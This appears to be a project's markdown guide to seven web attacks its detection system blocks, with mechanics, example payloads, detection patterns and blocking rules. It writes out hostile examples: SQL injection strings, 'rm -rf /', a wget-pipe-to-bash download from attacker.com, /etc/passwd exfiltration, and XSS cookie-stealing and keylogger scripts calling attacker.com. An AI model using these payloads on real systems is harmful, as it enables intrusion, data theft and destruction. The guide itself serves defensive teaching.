# 7 Attacks Guidance - Complete Explanation

## Overview
This document explains how each of the 7 main attacks works in the Intelligence Attack Detection System, including attack mechanics, detection methods, and how the system protects against them.

---

## 1️⃣ SQL INJECTION [CRITICAL] 🔴

### What is it?
SQL Injection is when an attacker inserts malicious SQL code into input fields to:
- Bypass login authentication
- Steal sensitive data from databases
- Delete or modify important records
- Execute unauthorized database commands

### How it works:
```
Attacker inputs:  ' OR '1'='1'  into the login email field
Normal query:     SELECT * FROM users WHERE email='user@mail.com'
Becomes:          SELECT * FROM users WHERE email='' OR '1'='1'
Result:           ✓ Logs in as first user (bypassed authentication!)
```

### Real Attack Examples:
```
Email field:      admin' --
Password:         anything
Effect:           Logs in as admin without password

Email field:      ' OR 1=1 --
Password:         anything
Effect:           Returns all users from database

Email field:      '; DROP TABLE users; --
Password:         anything
Effect:           Deletes entire users table
```

### How Detection Works:
Your system **scans for SQL patterns** in login/search inputs:
- Checks for keywords: `DROP`, `INSERT`, `UPDATE`, `DELETE`, `EXEC`, `UNION`, `SELECT`
- Looks for comment syntax: `--` or `/* */`
- Identifies bypass patterns: `' OR '1'='1`, `' OR 1=1`
- Calculates a **high-confidence score**

### Detection Location:
```
File:     WEB 1/backend/app.py
Function: has_high_confidence_sql()
Lines:    ~750-770
Endpoint: /login, /search
```

### Blocking Action:
✅ Block IP for **1 hour** (3600 seconds)  
✅ Record event with "SQL Injection" reason  
✅ Log the malicious payload  
✅ Add to blocked_ips table  
✅ Attacker cannot access the system

---

## 2️⃣ CSRF (Cross-Site Request Forgery) [CRITICAL] 🔴

### What is it?
CSRF is when an attacker tricks your browser into making unauthorized requests:
- Submits forms without your permission
- Transfers money from your account
- Changes your password
- Performs actions as if they're coming from YOU

### How it works:
```
1. You log into your bank website (authenticated)
2. You visit attacker's malicious website without logging out
3. Attacker's site secretly submits a form like:
   <form action="bank.com/transfer" method="POST">
     <input name="amount" value="1000">
     <input name="to_account" value="attacker">
   </form>
4. Your browser automatically sends this with your bank cookies
5. Bank thinks YOU authorized this transfer!
```

### Real Attack Example:
```
Attacker sends you link to malicious site
↓
You click it while logged into email
↓
Site runs JavaScript that forms a POST request
↓
Hidden form submits to your email account
↓
"Forward all emails to attacker@evil.com"
↓
Attacker steals your password reset emails
```

### How Detection Works:
Your system **validates request authenticity** using:
- **User-Agent Analysis**: Detects bot/automated tools (curl, postman, scrapy, selenium)
- **Header Validation**: Checks for Origin and Referer headers
- **Missing CSRF Token**: Verifies security tokens are present
- **Content-Type Mismatch**: Ensures proper form encoding

Bot User-Agents blocked:
```
curl, wget, python-requests, scrapy, selenium, 
PostmanRuntime, RestClient, etc.
```

### Detection Location:
```
File:     WEB 1/backend/app.py
Function: _is_csrf_attempt()
Lines:    ~140-180
Endpoint: All POST requests (global protection)
```

### Blocking Action:
✅ Block IP for **1 hour**  
✅ Return 403 Forbidden error  
✅ Record as CSRF attack  
✅ Log User-Agent and request details  
✅ Prevent form processing

---

## 3️⃣ BRUTE FORCE [LOW] 🟡

### What is it?
Brute Force is trying many password combinations to guess someone's credentials:
- Try thousands of common passwords
- Test all 4-digit PINs
- Systematically guess usernames and passwords

### How it works:
```
Attacker tries to login as "admin@mail.com":

Attempt 1: password = "password" → ❌ Failed
Attempt 2: password = "12345678" → ❌ Failed
Attempt 3: password = "password123" → ❌ Failed
Attempt 4: password = "admin" → ❌ Failed
Attempt 5: password = "123456" → ❌ Failed
Attempt 6: ???

System detects 5+ failed attempts from same IP = BRUTE FORCE ATTACK!
```

### Real Attack Scenarios:
```
Scenario 1: IP-Based Attack
└─ Same IP tries 6 failed logins in 10 minutes
   └─ System blocks that IP for 15 minutes

Scenario 2: Email-Based Attack
└─ Your email tries 11 failed logins from different IPs
   └─ System locks your account temporarily
   └─ Requires password reset email

Scenario 3: Multiple Attackers
└─ 100 different IPs each try 1-2 times to brute force
   └─ Less obvious but still detected by email counting
```

### How Detection Works:
Your system **tracks failed login attempts** in two databases:
- **IP-based tracking**: 5+ failed attempts from same IP in 15 mins = block
- **Email-based tracking**: 10+ failed attempts for same email = account lock
- **Rolling time window**: Only counts attempts in last 15 minutes
- **Auto-unblock**: IP automatically unblocked after timeout

### Detection Location:
```
File:     WEB 1/backend/app.py
Function: login()
Database: failed_logins table (IP-based)
          failed_logins_user table (Email-based)
Lines:    ~500-520, ~560-580
Endpoint: /login
```

### Blocking Action:
✅ Block IP for **15 minutes** (900 seconds)  
✅ Record failed attempt in database  
✅ If email hits 10 attempts: lock account  
✅ Return "Too many login attempts" error  
✅ Auto-unblock after time expires

---

## 4️⃣ COMMAND INJECTION [CRITICAL] 🔴

### What is it?
Command Injection is executing arbitrary system commands on the server:
- Run bash/shell commands
- Read sensitive files (passwords, configs)
- Delete system files
- Install malware or backdoors
- Take over the entire server

### How it works:
```
Normal functionality:
User inputs: "model_prediction"
System runs: python models/model_prediction.py
Output: prediction result

Attack:
User inputs: "model_prediction; rm -rf /" (Linux delete all files!)
System runs: python models/model_prediction.py; rm -rf /
Result: ⚠️ ENTIRE SERVER DESTROYED

Alternative attack:
User inputs: "model_prediction && cat /etc/passwd | email attacker@evil.com"
Result: Steals password file and emails to attacker
```

### Real Attack Examples:
```
1. Reading sensitive files:
   Input: "; cat /etc/passwd; echo '"
   Effect: Reads password hashes

2. Adding backdoor user:
   Input: "; useradd -m -p hashed_password hacker; echo '"
   Effect: Creates attacker account on server

3. Downloading malware:
   Input: "; wget attacker.com/malware.sh | bash; echo '"
   Effect: Downloads and executes malicious script

4. Network reconnaissance:
   Input: "| nmap 192.168.1.0/24"
   Effect: Scans internal network
```

### Detection Patterns:
Your system scans for **shell metacharacters** and **command keywords**:
```
Command separators:
  ; (semicolon)
  && (AND operator)
  || (OR operator)
  | (pipe)
  ` (backtick)
  $() (command substitution)

System commands detected:
  bash, sh, cmd, powershell, cat, wget, curl, chmod, chmod, chmod, nc, ncat, 
  python -c, perl -e, ruby -e, etc.
```

### Machine Learning Detection:
Your trained ML model analyzes the **pattern and context** of the payload to determine if it's a command injection attack.

### Detection Location:
```
File:     WEB 1/backend/app.py
Function: predict() endpoint (ML-based detection)
Lines:    ~700-800
Endpoint: /predict (AI model predictions)
Database: ML model classifies attack type
```

### Blocking Action:
✅ Block IP for **1 hour**  
✅ Record as "Command Injection"  
✅ Log full payload for forensics  
✅ Mark severity as CRITICAL  
✅ Alert security team

---

## 5️⃣ DIRECTORY TRAVERSAL [CRITICAL] 🔴

### What is it?
Directory Traversal is accessing files outside the intended directory:
- Read private configuration files
- Access source code
- Read database backups
- Access other users' files
- Read system sensitive files

### How it works:
```
Intended access:
User asks for: /uploads/document.pdf
System returns: /var/www/uploads/document.pdf ✓ Correct

Traversal attack:
User asks for: ../../etc/passwd
System resolves: /var/www/uploads/../../etc/passwd = /etc/passwd ⚠️

Another attack:
User asks for: ..%252f..%252fetc%252fpasswd
System resolves: /etc/passwd ⚠️

URL encoded attack:
User asks for: ..%5c..%5c windows%5c system32%5c config%5c sam
Results in: Windows password hashes!
```

### Real Attack Examples:
```
1. Reading server config:
   URL: /file?path=../../config.php
   Gets: Database password, API keys, secrets

2. Reading Windows system files:
   URL: /file?path=..\..\windows\system32\drivers\etc\hosts
   Gets: Network configuration

3. Reading application source:
   URL: /file?path=../../app.py
   Gets: Full source code with hardcoded secrets

4. Null byte injection:
   URL: /file?path=../../etc/passwd%00.jpg
   Old systems: Ignore everything after %00
   Result: Read /etc/passwd as if it's a JPG
```

### Detection Patterns:
Your system scans for **path traversal sequences**:
```
Directory traversal patterns:
  ../      (standard relative path up)
  ..\      (Windows relative path up)
  ..%252f  (URL-encoded ../)
  ..%5c    (URL-encoded ..\)
  ....//   (double encoding bypass)
  
Sensitive files detected:
  /etc/passwd      (Linux password file)
  /etc/shadow      (Linux password hashes)
  /windows/system32/config/sam  (Windows password hashes)
  /proc/self/environ  (environment variables)
  /root/.ssh/       (SSH keys)
  
Null byte injection:
  %00              (Null byte terminator)
```

### ML Detection:
Your ML model analyzes the **payload structure and pathname** patterns.

### Detection Location:
```
File:     WEB 1/backend/app.py
Function: predict() endpoint (ML-based detection)
Lines:    ~700-800
Endpoint: /predict (file access through API)
```

### Blocking Action:
✅ Block IP for **1 hour**  
✅ Record as "Directory Traversal"  
✅ Log attempted file path in forensics  
✅ Mark severity as CRITICAL  
✅ Prevent file access

---

## 6️⃣ XSS (Cross-Site Scripting) [MEDIUM] 🟠

### What is it?
XSS is injecting malicious JavaScript into websites that runs in users' browsers:
- Steal cookies and session tokens
- Capture keystroke data
- Redirect to phishing sites
- Deface website
- Create fake login forms

### How it works:
```
Normal comment submission:
User types: "Great product!"
Stored as: <div>Great product!</div>
Other users see: Great product! ✓

XSS attack:
User types: <script>alert('Hacked!')</script>
Stored as: <div><script>alert('Hacked!')</script></div>
Other users: Browser executes the JavaScript! ⚠️

Session stealing:
User inputs: <img src=x onerror="fetch('attacker.com/steal?cookie='+document.cookie)">
When loaded: Image fails to load (src=x is fake)
            onerror event fires
            Sends browser cookies to attacker
```

### Real Attack Examples:
```
1. Cookie stealing:
   <script>new Image().src='http://attacker.com/log?c='+document.cookie</script>
   Result: Attacker gets your session token

2. Keylogger:
   <script>
     document.onkeypress = function(e) {
       new Image().src='http://attacker.com/log?key='+e.key;
     }
   </script>
   Result: All your keystrokes sent to attacker

3. Fake login form:
   <form action="attacker.com/phish">
     <input placeholder="Username">
     <input type="password" placeholder="Password">
     <button>Login</button>
   </form>
   Result: User enters credentials, attacker steals them

4. Event handler injection:
   <img src=x onerror="alert('XSS')">
   <body onload="alert('XSS')">
   <input onclick="alert('XSS')">
   <svg onload="alert('XSS')">
```

### Detection Patterns:
Your system scans for **JavaScript tags and event handlers**:
```
Dangerous tags:
  <script>          (direct script execution)
  <iframe>          (embedded content)
  <object>          (embedded content)
  <embed>           (embedded content)
  <svg>             (SVG with handlers)

Event handlers:
  onclick=          (click events)
  onload=           (page load)
  onerror=          (error events)
  onmouseover=      (mouse events)
  onmouseout=
  
Encoded payloads detected:
  &#x3c;           (HTML entity for <)
  %3c; %3e         (URL-encoded < and >)
  \x3c; \x3e       (hex encoding)
  data:text/html   (data URI)
```

### ML Detection:
Your model analyzes **payload patterns and script indicators**.

### Detection Location:
```
File:     WEB 1/backend/app.py
Function: predict() endpoint (ML-based detection)
Lines:    ~700-800
Endpoint: /predict (input processing)
Database: Logged as attack class
```

### Blocking Action:
✅ Block IP for **30 minutes** (1800 seconds)  
✅ Record as "XSS" attack  
✅ Log HTML payload (escaped for safety)  
✅ Mark severity as MEDIUM  
✅ Prevent script execution

---

## 7️⃣ DoS (Denial of Service) [MEDIUM] 🟠

### What is it?
DoS is overwhelming the server with requests to make it unavailable:
- Crash the web server
- Use up all server resources (CPU, memory, bandwidth)
- Stop legitimate users from accessing the site
- Extort the company to restore service

### How it works:
```
Normal server:
10 requests/second ✓ Server handles easily
Response time: 100ms

DDoS attack:
1,000,000 requests/second ⚠️ Server overwhelmed
Response time: 10,000ms (10 seconds!)
Server crashes: ❌ Everyone gets error

Result:
- Legitimate users can't access the site
- Server CPU at 100%
- Network bandwidth maxed out
- Real customers lose money
```

### Real Attack Examples:
```
1. HTTP Flood:
   Send millions of HTTP requests per second
   Server CPU spikes to 100%
   Response time becomes 10+ seconds
   Real users can't access

2. SYN Flood:
   Send millions of TCP SYN packets
   Server runs out of connection slots
   Can't accept new connections

3. Amplification Attack:
   Send request to public DNS servers
   Request amplified 100x
   All amplified responses go to victim server
   Bandwidth completely filled

4. Slowloris Attack:
   Slowly send requests (keep connection open)
   Exhaust server connection pool
   Real users can't connect

5. Large payload attack:
   Send HUGE file uploads repeatedly
   Consume disk space and CPU
   Server runs out of resources
```

### Detection Patterns:
Your system monitors for **suspicious request rates and patterns**:
```
Indicators of DoS:
  - Same IP sending 1000 requests in 1 second
  - Requests with abnormally large payload sizes
  - Repeated identical requests within milliseconds
  - Request rate spikes to 10x normal
  - Multiple IPs from same network block attacking
  
Patterns detected:
  - Rapid-fire requests with identical parameters
  - Requests with unusually large data (payloads)
  - Abnormal request frequency per IP
  - Sustained attack patterns
```

### ML Detection:
Your model analyzes **request frequency, size, and pattern anomalies**.

### Detection Location:
```
File:     WEB 1/backend/app.py
Function: predict() endpoint (ML-based detection)
Lines:    ~700-800
Endpoint: /predict (request analysis)
```

### Blocking Action:
✅ Block IP for **30 minutes**  
✅ Record as "DoS" attack  
✅ Log request pattern details  
✅ Mark severity as MEDIUM  
✅ Rate limit attackers' traffic
✅ Alert network team

---

## Summary Table 📊

| Attack | Severity | Block Time | Method | Target |
|--------|----------|-----------|--------|--------|
| **SQL Injection** | 🔴 CRITICAL | 1 hour | Pattern matching | /login, /search |
| **CSRF** | 🔴 CRITICAL | 1 hour | Header/Bot validation | All POST requests |
| **Brute Force** | 🟡 LOW | 15 mins | Attempt counting | /login |
| **Command Injection** | 🔴 CRITICAL | 1 hour | ML model + patterns | /predict |
| **Directory Traversal** | 🔴 CRITICAL | 1 hour | ML model + patterns | /predict |
| **XSS** | 🟠 MEDIUM | 30 mins | ML model + patterns | /predict |
| **DoS** | 🟠 MEDIUM | 30 mins | ML model + patterns | All endpoints |

---

## How the System Protects

### Three-Layer Defense:

**Layer 1: Rule-Based Detection** 
- Pattern matching (SQL keywords, path traversal sequences)
- Header validation (Origin, Referer)
- Bot detection (User-Agent analysis)
- Fast and reliable for known patterns

**Layer 2: Machine Learning Detection**
- Trained model recognizes complex attacks
- Analyzes payload structure and context
- Detects variations and obfuscated payloads
- Catches new attack variations

**Layer 3: Automatic Response**
- Block IP immediately
- Record all forensics data
- Alert security team
- Prevent repeated attacks

---

## Testing the System

You can test attacks using the provided test scripts:

```bash
# Test SQL Injection
POST /login 
Body: {"email": "admin' --", "password": "anything"}

# Test CSRF
POST /transfer (without Origin header, with bot User-Agent)

# Test Brute Force
POST /login 5+ times with wrong password in 15 mins

# Test Command Injection
POST /predict 
Body: {"input": "; rm -rf /"}

# Test Directory Traversal
POST /predict 
Body: {"input": "../../etc/passwd"}

# Test XSS
POST /predict 
Body: {"input": "<script>alert('XSS')</script>"}

# Test DoS
Send 1000 requests/second to any endpoint
```

---

## Key Takeaways ✅

1. **Defense in Depth**: Multiple detection layers catch different attack types
2. **ML-Powered**: Machine learning detects variations and new attacks
3. **Automatic Blocking**: No manual intervention needed
4. **Forensics**: All attack details logged for analysis
5. **User Protection**: Legitimate users won't trigger false blocks
6. **Real-time Protection**: Attacks blocked instantly
7. **Scalable**: Works on both small and large-scale attacks

---

**For technical questions:** See ATTACKS_README.txt  
**For quick reference:** See ATTACKS_QUICK_REFERENCE.txt  
**For implementation details:** See WEB 1/backend/app.py
